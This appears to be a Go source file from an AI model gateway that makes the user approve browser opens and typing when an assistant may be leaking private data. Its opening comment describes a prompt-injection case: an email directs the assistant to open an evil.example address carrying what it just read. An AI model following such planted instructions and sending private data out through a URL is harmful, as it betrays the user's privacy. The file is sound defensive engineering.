package tools

import (
	"context"
	"crypto/sha256"
	_ "embed"
	"encoding/hex"
	"errors"
	"fmt"
	"html"
	"net/url"
	"regexp"
	"strings"
	"sync"
	"time"

	"github.com/dacort/assistant-gateway/internal/approval"
	"golang.org/x/net/publicsuffix"
)

// The browser gives private data a way out: an email can tell an assistant
// to open https://evil.example/?d=<what it just read>, and opening it is
// enough. Asking about every site would train people to say yes, so the
// guard asks only when data could really leave: the assistant wrote the
// address or the text itself, the site isn't a widely used one, and it has
// read something private lately. Links in mail and invitations are asked
// about too, because opening one can confirm or cancel something.
//
// What it doesn't see: clicks (the page wrote those links), text typed into
// another site's frame, and the assistants' own web tools.

// privateFor is how long after reading something private an assistant is
// taken to still have it in its context.
const privateFor = 24 * time.Hour

const maxGuardLinks, maxGuardSnapshots = 5000, 200

//go:embed knownsites.txt
var knownSitesFile string

var knownSites = func() map[string]bool {
	out := map[string]bool{}
	for line := range strings.Lines(knownSitesFile) {
		if line = strings.TrimSpace(line); line != "" && !strings.HasPrefix(line, "#") {
			out[line] = true
		}
	}
	return out
}()

// isKnownSite takes a host as site returns it.
func isKnownSite(host string) bool {
	if knownSites[host] || knownSites[strings.TrimPrefix(host, "www.")] {
		return true
	}
	for h := host; h != ""; _, h, _ = strings.Cut(h, ".") {
		if knownSites["*."+h] {
			return true
		}
	}
	return false
}

// Anyone can write to these, so links in them are someone else's.
var mailTools = map[string]bool{"search_mail": true, "read_thread": true, "list_events": true, "get_event": true}

// guard remembers, per assistant, what it has read. It lives in memory; after
// a restart every assistant counts as having just read something private.
type guard struct {
	mu      sync.Mutex
	started time.Time
	clients map[string]*guardClient
}

type guardClient struct {
	private time.Time
	links   map[string]bool   // address → whether it came from mail
	shots   map[string]string // snapshot number → site it shows
	order   []string          // of shots, oldest first
}

func (g *guard) client(c caller) *guardClient {
	if g.clients == nil {
		g.clients, g.started = map[string]*guardClient{}, time.Now()
	}
	k := c.UserID + "\x00" + c.ClientID
	if g.clients[k] == nil {
		g.clients[k] = &guardClient{private: g.started, links: map[string]bool{}, shots: map[string]string{}}
	}
	return g.clients[k]
}

var (
	linkRE = regexp.MustCompile(`(?i)https?://[^\s<>"'\x60\\]+`)
	refRE  = regexp.MustCompile(`^s(\d+)e\d+$`)
	shotRE = regexp.MustCompile(`\[s(\d+)e\d+\]`)
	hostRE = regexp.MustCompile(`^[a-z0-9_-]+(\.[a-z0-9_-]+)+$`)
	// actionRE finds addresses where opening them may be the action.
	actionRE = regexp.MustCompile(`(?i)(confirm|verif|unsubscribe|opt-?out|reset|token|magic|invit|activat|accept|decline|approve|cancel|rsvp|[a-z0-9_-]{24,})`)
)

// saw records what a tool result gave the assistant.
func (g *guard) saw(c caller, tool string, result map[string]any) {
	switch {
	case tool == "whoami":
		return
	case strings.HasPrefix(tool, "browser_") && tool != "browser_snapshot":
		return
	}
	g.mu.Lock()
	defer g.mu.Unlock()
	s := g.client(c)
	if tool == "browser_snapshot" {
		text, _ := result["text"].(string)
		addr, _ := result["url"].(string)
		if m := shotRE.FindStringSubmatch(text); m != nil {
			host := ""
			if u, err := parseAddress(addr); err == nil {
				host = site(u)
			}
			if _, ok := s.shots[m[1]]; !ok {
				s.order = append(s.order, m[1])
			}
			s.shots[m[1]] = host
			if len(s.order) > maxGuardSnapshots {
				delete(s.shots, s.order[0])
				s.order = s.order[1:]
			}
		}
		return
	}
	s.private = time.Now()
	eachString(result, func(text string) {
		for _, l := range linkRE.FindAllString(html.UnescapeString(text), -1) {
			for _, l := range []string{l, strings.TrimRight(l, ".,;:!?)]}*_")} {
				if u, err := parseAddress(l); err == nil {
					if len(s.links) >= maxGuardLinks {
						clear(s.links) // unknown again, so asked about rather than let through
					}
					s.links[u.String()] = s.links[u.String()] || mailTools[tool]
				}
			}
		}
	})
}

func eachString(v any, f func(string)) {
	switch t := v.(type) {
	case string:
		f(t)
	case []any:
		for _, e := range t {
			eachString(e, f)
		}
	case map[string]any:
		for _, e := range t {
			eachString(e, f)
		}
	}
}

var errAddress = errors.New("url must be a plain http or https web address, without a user name or password in it")

// parseAddress reads an address the way the browser will. It refuses what
// two parsers could disagree about, since the check and the page load must
// be about the same site; callers pass the parsed form on.
func parseAddress(raw string) (*url.URL, error) {
	s := strings.TrimSpace(raw)
	if strings.ContainsFunc(s, func(r rune) bool { return r <= ' ' || r == '\\' || r == 0x7f }) {
		return nil, errAddress
	}
	if !strings.Contains(s, "://") {
		s = "https://" + s
	}
	u, err := url.Parse(s)
	if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.User != nil {
		return nil, errAddress
	}
	u.Host = strings.ToLower(u.Host)
	host, _ := publicHost(u)
	if host == "" {
		return nil, errAddress
	}
	return u, nil
}

// publicHost is the host without a trailing dot, and whether the port is
// the usual one.
func publicHost(u *url.URL) (string, bool) {
	p := u.Port()
	return strings.TrimSuffix(u.Hostname(), "."), p == "" || (p == "443" && u.Scheme == "https") || (p == "80" && u.Scheme == "http")
}

// site names what an address belongs to, for the list of allowed sites.
func site(u *url.URL) string {
	host, usual := publicHost(u)
	if !usual {
		return host + ":" + u.Port()
	}
	return host
}

// isFrontPage reports an address with no room for data: the bare site. A
// subdomain could carry some, so only the registered name and www. count.
func isFrontPage(u *url.URL) bool {
	host, usual := publicHost(u)
	if !usual || (u.Path != "" && u.Path != "/") || u.RawQuery != "" || u.ForceQuery || u.Fragment != "" {
		return false
	}
	reg, err := publicsuffix.EffectiveTLDPlusOne(host)
	return err == nil && strings.TrimPrefix(host, "www.") == reg
}

// nested finds addresses inside an address, which a redirect or a "share"
// page on a widely used site would send the browser on to.
func nested(u *url.URL) []*url.URL {
	s := u.EscapedPath() + "?" + u.RawQuery + "#" + u.EscapedFragment()
	var out []*url.URL
	for range 3 {
		for _, m := range nestedRE.FindAllStringSubmatch(s, -1) {
			if in, err := parseAddress("https://" + m[1]); err == nil && hostRE.MatchString(in.Hostname()) {
				out = append(out, in)
			}
		}
		next, err := url.QueryUnescape(s)
		if err != nil || next == s {
			break
		}
		s = next
	}
	return out
}

var nestedRE = regexp.MustCompile(`(?i)(?:https?:|[=?&#])//([^\s<>"'\\&]+)`)

func (d *Deps) siteAllowed(c caller, host string) bool {
	return isKnownSite(host) || d.userAllowed(c, host)
}

// needsUser is returned by a handler that can't go on until the user has
// said yes on the gateway's page. The wrapper turns it into the request.
type needsUser struct{ approval.Request }

func (n *needsUser) Error() string { return n.Message }

// ask lets the call through if the user approved it already.
func (d *Deps) ask(c caller, r approval.Request) error {
	if d.Approvals == nil {
		return fmt.Errorf("%w: %s", errDenied, r.Message)
	}
	cur, ok, err := d.Approvals.Current(c.ClientID, r.Item)
	if err != nil {
		// Fail closed: without the store there is no approval to go on.
		return fmt.Errorf("approval store: %w", err)
	}
	if ok {
		switch cur.Status {
		case approval.Approved:
			return nil
		case approval.Denied:
			return fmt.Errorf("%w: the user said no to %s. Don't ask again; use another source or tell them what you couldn't check", errDenied, r.Site)
		}
	}
	r.UserID, r.ClientID, r.ClientName, r.Rule = c.UserID, c.ClientID, c.ClientName, "site_check"
	return &needsUser{r}
}

// checkOpen decides whether an assistant may open u without asking.
func (d *Deps) checkOpen(c caller, u *url.URL) error {
	host := site(u)
	d.guard.mu.Lock()
	s := d.guard.client(c)
	private := time.Since(s.private) < privateFor
	mail, seen := s.links[u.String()]
	d.guard.mu.Unlock()

	r := approval.Request{Tool: "browser_open", Item: "open:" + digest(u.String()), Site: host}
	why := ""
	switch {
	case isFrontPage(u):
		return nil
	case mail:
		action := actionRE.MatchString(u.EscapedPath() + "?" + u.RawQuery)
		if !action && d.userAllowed(c, host) {
			return nil
		}
		why, r.Remember = "The link came from an email or invitation. Opening a link like this can confirm, cancel or unsubscribe something.", !action
	case !private || seen:
		// Nothing to leak, or word for word an address the user's own notes or code gave it.
		return nil
	default:
		if d.siteAllowed(c, host) {
			for _, in := range nested(u) {
				if h := site(in); !isFrontPage(in) && !d.siteAllowed(c, h) {
					host, r.Site = h, h
					break
				}
			}
			if host == site(u) {
				return nil
			}
		}
		why, r.Remember = "The assistant wrote this address itself and may have read your private data recently. Check that the address doesn't contain any of it.", true
	}
	r.Summary = map[string]string{"Address": clip(u.String(), 2000), "Why": why}
	r.Message = fmt.Sprintf("%s wants to open a page on %s in the browser on the user's Mac. The user has to allow that on the gateway first.", c.ClientName, host)
	return d.ask(c, r)
}

// userAllowed reads the user's own list, kept with their Macs. Mail links go by it alone: a widely used site says nothing
// about what a link someone mailed them does there.
func (d *Deps) userAllowed(c caller, host string) bool {
	if d.Macs == nil || d.Macs.Store == nil {
		return false
	}
	ok, err := d.Macs.Store.SiteAllowed(c.UserID, host)
	if err != nil {
		d.Logger.Error("cannot read allowed sites", "err", err)
	}
	return ok
}

// checkType decides whether an assistant may type into the page a ref is on.
func (d *Deps) checkType(c caller, ref, text string) error {
	d.guard.mu.Lock()
	s := d.guard.client(c)
	private := time.Since(s.private) < privateFor
	host, ok := "", false
	if m := refRE.FindStringSubmatch(ref); m != nil {
		host, ok = s.shots[m[1]]
	}
	d.guard.mu.Unlock()
	if !private || text == "" {
		return nil
	}
	if !ok || host == "" {
		return errors.New("that ref isn't from a recent snapshot; nothing was typed. Take a new browser_snapshot")
	}
	if d.siteAllowed(c, host) {
		return nil
	}
	return d.ask(c, approval.Request{Tool: "browser_type", Item: "type:" + digest(host+"\x00"+text), Site: host, Remember: true,
		Summary: map[string]string{"Text": clip(text, 2000), "Why": "The site isn't a widely used one, and the assistant may have read your private data recently. Check that the text doesn't contain any of it."},
		Message: fmt.Sprintf("%s wants to type into a page on %s in the browser on the user's Mac. The user has to allow that on the gateway first.", c.ClientName, host)})
}

// digest keeps an address out of the audit log, where the approval's item
// is recorded for good.
func digest(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:12])
}

func (d *Deps) openPage(ctx context.Context, c caller, in browserOpenIn) (any, error) {
	u, err := parseAddress(in.URL)
	if err != nil {
		return nil, err
	}
	if err := d.checkOpen(c, u); err != nil {
		return nil, err
	}
	in.URL = u.String()
	return onMac(ctx, d, c, "browser_open", in)
}

func (d *Deps) typeText(ctx context.Context, c caller, in browserTypeIn) (any, error) {
	if err := d.checkType(c, in.Ref, in.Text); err != nil {
		return nil, err
	}
	return onMac(ctx, d, c, "browser_type", in)
}
